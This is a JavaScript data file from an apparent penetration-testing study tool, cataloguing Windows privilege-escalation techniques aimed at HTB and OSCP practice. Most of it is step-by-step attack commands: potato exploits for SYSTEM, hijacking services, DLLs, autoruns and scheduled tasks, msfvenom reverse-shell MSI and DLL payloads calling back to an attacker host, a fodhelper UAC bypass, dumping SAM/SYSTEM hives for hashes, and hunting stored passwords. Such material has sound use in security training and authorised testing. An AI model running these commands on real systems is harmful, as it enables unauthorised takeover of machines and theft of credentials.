// ============================================================
// NullPath Domain — Windows Privilege Escalation
// ============================================================

import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.WINDOWS_PRIVESC,
  name: 'Windows Privilege Escalation',
  tagline: 'From user to SYSTEM — SeImpersonate to services to registry.',

  overview: {
    description: `Windows privilege escalation exploits misconfigurations in services, registry, tokens, and the Windows security model to escalate from a standard user or service account to NT AUTHORITY\\SYSTEM. The Windows privesc landscape is dominated by token impersonation (potato attacks), service misconfigurations, and registry abuse. Unlike Linux, Windows privesc often revolves around "whoami /priv" and the specific privileges assigned to the current user.`,
    whyItMatters: [
      'Required on most HTB/OSCP Windows machines after initial foothold',
      'SeImpersonatePrivilege alone opens up the entire potato family of attacks',
      'Service misconfigurations are extremely common in enterprise environments',
      'AlwaysInstallElevated is a one-command root on misconfigured systems',
      'Windows Defender and UAC add complexity compared to Linux privesc',
    ],
    prerequisites: [
      'Basic Windows command line (cmd, PowerShell)',
      'Understanding of Windows services and the registry',
      'Familiarity with user tokens and privileges (whoami /priv)',
      'Basic understanding of Windows authentication (NTLM, Kerberos)',
    ],
    osFrequency: { htb: HTBFrequency.COMMON, oscp: HTBFrequency.COMMON, realWorld: HTBFrequency.COMMON },
  },

  attackSurface: {
    entryPoints: [
      { name: 'whoami /priv', description: 'Check current user privileges — SeImpersonate, SeBackup, SeRestore, SeDebug are all exploitable.', phase: AttackPhase.PRIVESC },
      { name: 'Services', description: 'Unquoted paths, weak permissions, writable binary paths, DLL hijacking.', phase: AttackPhase.PRIVESC },
      { name: 'Registry', description: 'AlwaysInstallElevated, autorun, service config keys writable by current user.', phase: AttackPhase.PRIVESC },
      { name: 'Scheduled Tasks', description: 'Tasks running as SYSTEM with writable scripts or binaries.', phase: AttackPhase.PRIVESC },
      { name: 'Credentials', description: 'Stored credentials in files, registry, PowerShell history, browser caches.', phase: AttackPhase.PRIVESC },
      { name: 'UAC Bypass', description: 'Bypass User Account Control to elevate from admin to high-integrity.', phase: AttackPhase.PRIVESC },
    ],
    commonMisconfigurations: [
      'SeImpersonatePrivilege on IIS/MSSQL service accounts',
      'Unquoted service paths with spaces in writable directories',
      'Weak service permissions (any user can modify service config)',
      'AlwaysInstallElevated enabled in both HKLM and HKCU',
      'DLL search order hijacking on writable PATH directories',
      'Stored credentials in winlogon registry, Unattend.xml, web.config',
      'PowerShell ConsoleHost_history.txt containing passwords',
      'Scheduled tasks running scripts from writable locations',
    ],
  },

  techniques: [
    {
      id: 'token-impersonation',
      name: 'Token Impersonation (Potato Family)',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'When the current user has SeImpersonatePrivilege (common on IIS, MSSQL service accounts), use a potato exploit to impersonate SYSTEM.',
      steps: [
        { command: 'whoami /priv', description: 'Check for SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege' },
        { command: 'JuicyPotato.exe -l 1337 -p c:\\windows\\system32\\cmd.exe -a "/c whoami" -t *', description: 'JuicyPotato (Windows Server 2016/2019)' },
        { command: 'PrintSpoofer.exe -i -c cmd', description: 'PrintSpoofer (Windows 10/Server 2019)' },
        { command: 'GodPotato.exe -cmd "cmd /c whoami"', description: 'GodPotato (works on most modern Windows)' },
        { command: 'SweetPotato.exe -p c:\\windows\\system32\\cmd.exe', description: 'SweetPotato (alternative, broad compatibility)' },
      ],
      indicators: [
        'whoami /priv shows SeImpersonatePrivilege Enabled',
        'Running as IIS APPPOOL, MSSQL, or other service accounts',
        'Running as LOCAL SERVICE or NETWORK SERVICE',
      ],
      tools: ['winpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'unquoted-service-path',
      name: 'Unquoted Service Path',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'When a service path has spaces and is not quoted, Windows tries each space-separated segment as a binary path. Place a malicious binary at the right location.',
      steps: [
        { command: 'wmic service get name,displayname,pathname,startmode | findstr /i auto | findstr /i /v "C:\\Windows\\\\" | findstr /i /v "\\""', description: 'Find unquoted service paths' },
        { command: 'sc qc <servicename>', description: 'Check service config for the full path' },
        { command: 'icacls "C:\\Program Files\\Vulnerable App\\"', description: 'Check write permissions on path segments' },
        { command: 'copy payload.exe "C:\\Program Files\\Vulnerable.exe"', description: 'Place payload at the unquoted path break' },
        { command: 'sc stop <servicename> && sc start <servicename>', description: 'Restart the service (or wait for reboot)' },
      ],
      indicators: [
        'Service path contains spaces and is not quoted',
        'You have write access to one of the intermediate directories',
      ],
      tools: ['winpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'service-permissions',
      name: 'Weak Service Permissions',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'If the current user can modify a service\'s binary path or configuration, point it to a malicious binary.',
      steps: [
        { command: 'accesschk.exe /accepteula -uwcqv "Authenticated Users" * -s', description: 'Check service permissions for current user' },
        { command: 'sc qc <vuln-service>', description: 'Query service config' },
        { command: 'sc config <vuln-service> binpath= "C:\\temp\\shell.exe"', description: 'Change binary path to payload' },
        { command: 'sc stop <vuln-service> && sc start <vuln-service>', description: 'Restart service to execute payload' },
      ],
      indicators: [
        'Service has SERVICE_CHANGE_CONFIG, SERVICE_ALL_ACCESS, or WRITE_DAC for your user/group',
        'WinPEAS highlights services with weak permissions',
      ],
      tools: ['winpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'always-install-elevated',
      name: 'AlwaysInstallElevated',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'When both HKLM and HKCU AlwaysInstallElevated keys are set to 1, any user can install MSI packages as SYSTEM.',
      steps: [
        { command: 'reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated', description: 'Check HKLM key' },
        { command: 'reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated', description: 'Check HKCU key' },
        { command: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f msi -o shell.msi', description: 'Generate malicious MSI' },
        { command: 'msiexec /quiet /qn /i shell.msi', description: 'Install MSI as SYSTEM' },
      ],
      indicators: [
        'Both registry keys set to 0x1',
        'WinPEAS highlights AlwaysInstallElevated',
      ],
      tools: ['winpeas', 'metasploit'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'dll-hijacking',
      name: 'DLL Hijacking',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'When a privileged service or application loads a DLL from a writable location (or a missing DLL), place a malicious DLL to get code execution as that service.',
      steps: [
        { command: 'procmon.exe', description: 'Use Process Monitor to find NAME NOT FOUND DLL loads from writable paths' },
        { command: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f dll -o hijacked.dll', description: 'Generate malicious DLL' },
        { command: 'copy hijacked.dll "C:\\writable\\path\\missing.dll"', description: 'Place DLL where the service looks' },
        { command: 'sc stop <service> && sc start <service>', description: 'Restart service to trigger DLL load' },
      ],
      indicators: [
        'Process Monitor shows DLL loads from writable directories',
        'Service loads DLLs from user-writable PATH locations',
        'Application installed in writable Program Files subfolder',
      ],
      tools: ['winpeas', 'metasploit'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'registry-autoruns',
      name: 'Registry Autorun Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Autorun programs execute on login. If the binary path in an autorun key is writable, replace it with a payload.',
      steps: [
        { command: 'reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', description: 'List autorun programs' },
        { command: 'reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', description: 'List user autorun programs' },
        { command: 'icacls "C:\\path\\to\\autorun.exe"', description: 'Check permissions on autorun binary' },
        { command: 'copy payload.exe "C:\\path\\to\\autorun.exe"', description: 'Replace with payload (if writable)' },
      ],
      indicators: [
        'Autorun points to a binary in a writable location',
        'Autorun binary can be replaced by current user',
      ],
      tools: ['winpeas'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.RARE,
    },
    {
      id: 'stored-credentials',
      name: 'Stored Credentials & Sensitive Files',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.BEGINNER,
      description: 'Windows stores credentials in many places — PowerShell history, Unattend.xml, web.config, saved WiFi passwords, and credential manager.',
      steps: [
        { command: 'type C:\\Users\\<user>\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt', description: 'PowerShell command history (often contains passwords)' },
        { command: 'dir /s /b C:\\*unattend.xml C:\\*sysprep.inf C:\\*web.config 2>nul', description: 'Search for config files with passwords' },
        { command: 'cmdkey /list', description: 'List stored credentials' },
        { command: 'runas /savecred /user:admin cmd.exe', description: 'Use stored credentials if found' },
        { command: 'reg query HKLM /f password /t REG_SZ /s', description: 'Search registry for password values' },
        { command: 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"', description: 'AutoLogon credentials' },
      ],
      indicators: [
        'PowerShell history contains commands with passwords',
        'Unattend.xml or web.config files found with cleartext credentials',
        'cmdkey /list shows saved credentials',
        'AutoLogon registry keys contain password',
      ],
      tools: ['winpeas'],
      relatedFindings: ['data-exposure'],
      htbFrequency: HTBFrequency.COMMON,
    },
    {
      id: 'scheduled-tasks',
      name: 'Scheduled Task Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Scheduled tasks running as SYSTEM that execute writable scripts or binaries can be hijacked.',
      steps: [
        { command: 'schtasks /query /fo LIST /v', description: 'List all scheduled tasks with details' },
        { command: 'schtasks /query /fo LIST /v | findstr /i "task to run" | findstr /i /v "system32"', description: 'Filter for non-system tasks' },
        { command: 'icacls "C:\\path\\to\\scheduled\\script.bat"', description: 'Check permissions on the task binary/script' },
        { command: 'echo C:\\temp\\shell.exe >> "C:\\path\\to\\scheduled\\script.bat"', description: 'Append payload to writable scheduled script' },
      ],
      indicators: [
        'Task runs as SYSTEM or another privileged account',
        'Task binary/script is writable by current user',
        'Task runs frequently (every minute/hour)',
      ],
      tools: ['winpeas', 'pspy'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'sebackup-privilege',
      name: 'SeBackupPrivilege Abuse',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'SeBackupPrivilege allows reading any file on the system regardless of ACLs. Extract SAM/SYSTEM hives or NTDS.dit.',
      steps: [
        { command: 'whoami /priv', description: 'Check for SeBackupPrivilege' },
        { command: 'reg save HKLM\\SAM C:\\temp\\sam', description: 'Dump SAM hive' },
        { command: 'reg save HKLM\\SYSTEM C:\\temp\\system', description: 'Dump SYSTEM hive' },
        { command: 'impacket-secretsdump -sam sam -system system LOCAL', description: 'Extract hashes from SAM/SYSTEM' },
      ],
      indicators: [
        'whoami /priv shows SeBackupPrivilege',
        'User is in Backup Operators group',
      ],
      tools: ['winpeas', 'impacket-secretsdump', 'evil-winrm'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'uac-bypass',
      name: 'UAC Bypass',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'Bypass User Account Control to elevate from medium to high integrity when the user is in the Administrators group but UAC is blocking.',
      steps: [
        { command: 'whoami /groups', description: 'Check if user is in Administrators group with medium integrity' },
        { command: 'reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v ConsentPromptBehaviorAdmin', description: 'Check UAC level' },
        { command: 'New-Item -Path HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command -Value cmd.exe -Force', description: 'Fodhelper UAC bypass (one of many methods)' },
        { command: 'fodhelper.exe', description: 'Trigger auto-elevated binary' },
      ],
      indicators: [
        'User is admin but running at medium integrity',
        'UAC is set to default (not Always Notify)',
        'Need to escalate from admin user to high integrity for further attacks',
      ],
      tools: ['winpeas', 'metasploit'],
      relatedFindings: [],
      htbFrequency: HTBFrequency.RARE,
    },
  ],

  decisionTree: {
    root: 'Run WinPEAS first, then follow this priority:',
    nodes: [
      {
        id: 'step1',
        question: '1. Check whoami /priv',
        children: [
          { label: 'SeImpersonatePrivilege → Potato family (instant SYSTEM)', technique: 'token-impersonation' },
          { label: 'SeBackupPrivilege → Dump SAM/SYSTEM hives', technique: 'sebackup-privilege' },
        ],
      },
      {
        id: 'step2',
        question: '2. Check stored credentials',
        children: [
          { label: 'PowerShell history, Unattend.xml, web.config → password reuse', technique: 'stored-credentials' },
          { label: 'cmdkey /list → runas /savecred', technique: 'stored-credentials' },
        ],
      },
      {
        id: 'step3',
        question: '3. Check services',
        children: [
          { label: 'Unquoted service path → binary placement', technique: 'unquoted-service-path' },
          { label: 'Weak service permissions → change binpath', technique: 'service-permissions' },
          { label: 'Missing DLL → DLL hijacking', technique: 'dll-hijacking' },
        ],
      },
      {
        id: 'step4',
        question: '4. Check registry',
        children: [
          { label: 'AlwaysInstallElevated → malicious MSI', technique: 'always-install-elevated' },
          { label: 'Writable autorun → replace binary', technique: 'registry-autoruns' },
        ],
      },
      {
        id: 'step5',
        question: '5. Check scheduled tasks and UAC',
        children: [
          { label: 'Writable scheduled task → inject payload', technique: 'scheduled-tasks' },
          { label: 'Admin user with medium integrity → UAC bypass', technique: 'uac-bypass' },
        ],
      },
    ],
  },

  tools: ['winpeas', 'wesng', 'evil-winrm', 'metasploit', 'impacket-secretsdump', 'hashcat'],
  relatedTechnologies: ['windows', 'smb', 'rdp', 'winrm'],

  seeAlso: {
    domains: ['linux-privesc', 'active-directory-domain'],
    externalLinks: [
      { name: 'HackTricks — Windows PrivEsc', url: 'https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation' },
      { name: 'PayloadsAllTheThings — Windows PrivEsc', url: 'https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md' },
      { name: 'Priv2Admin', url: 'https://github.com/gtworek/Priv2Admin' },
    ],
  },
};

export default domainData;
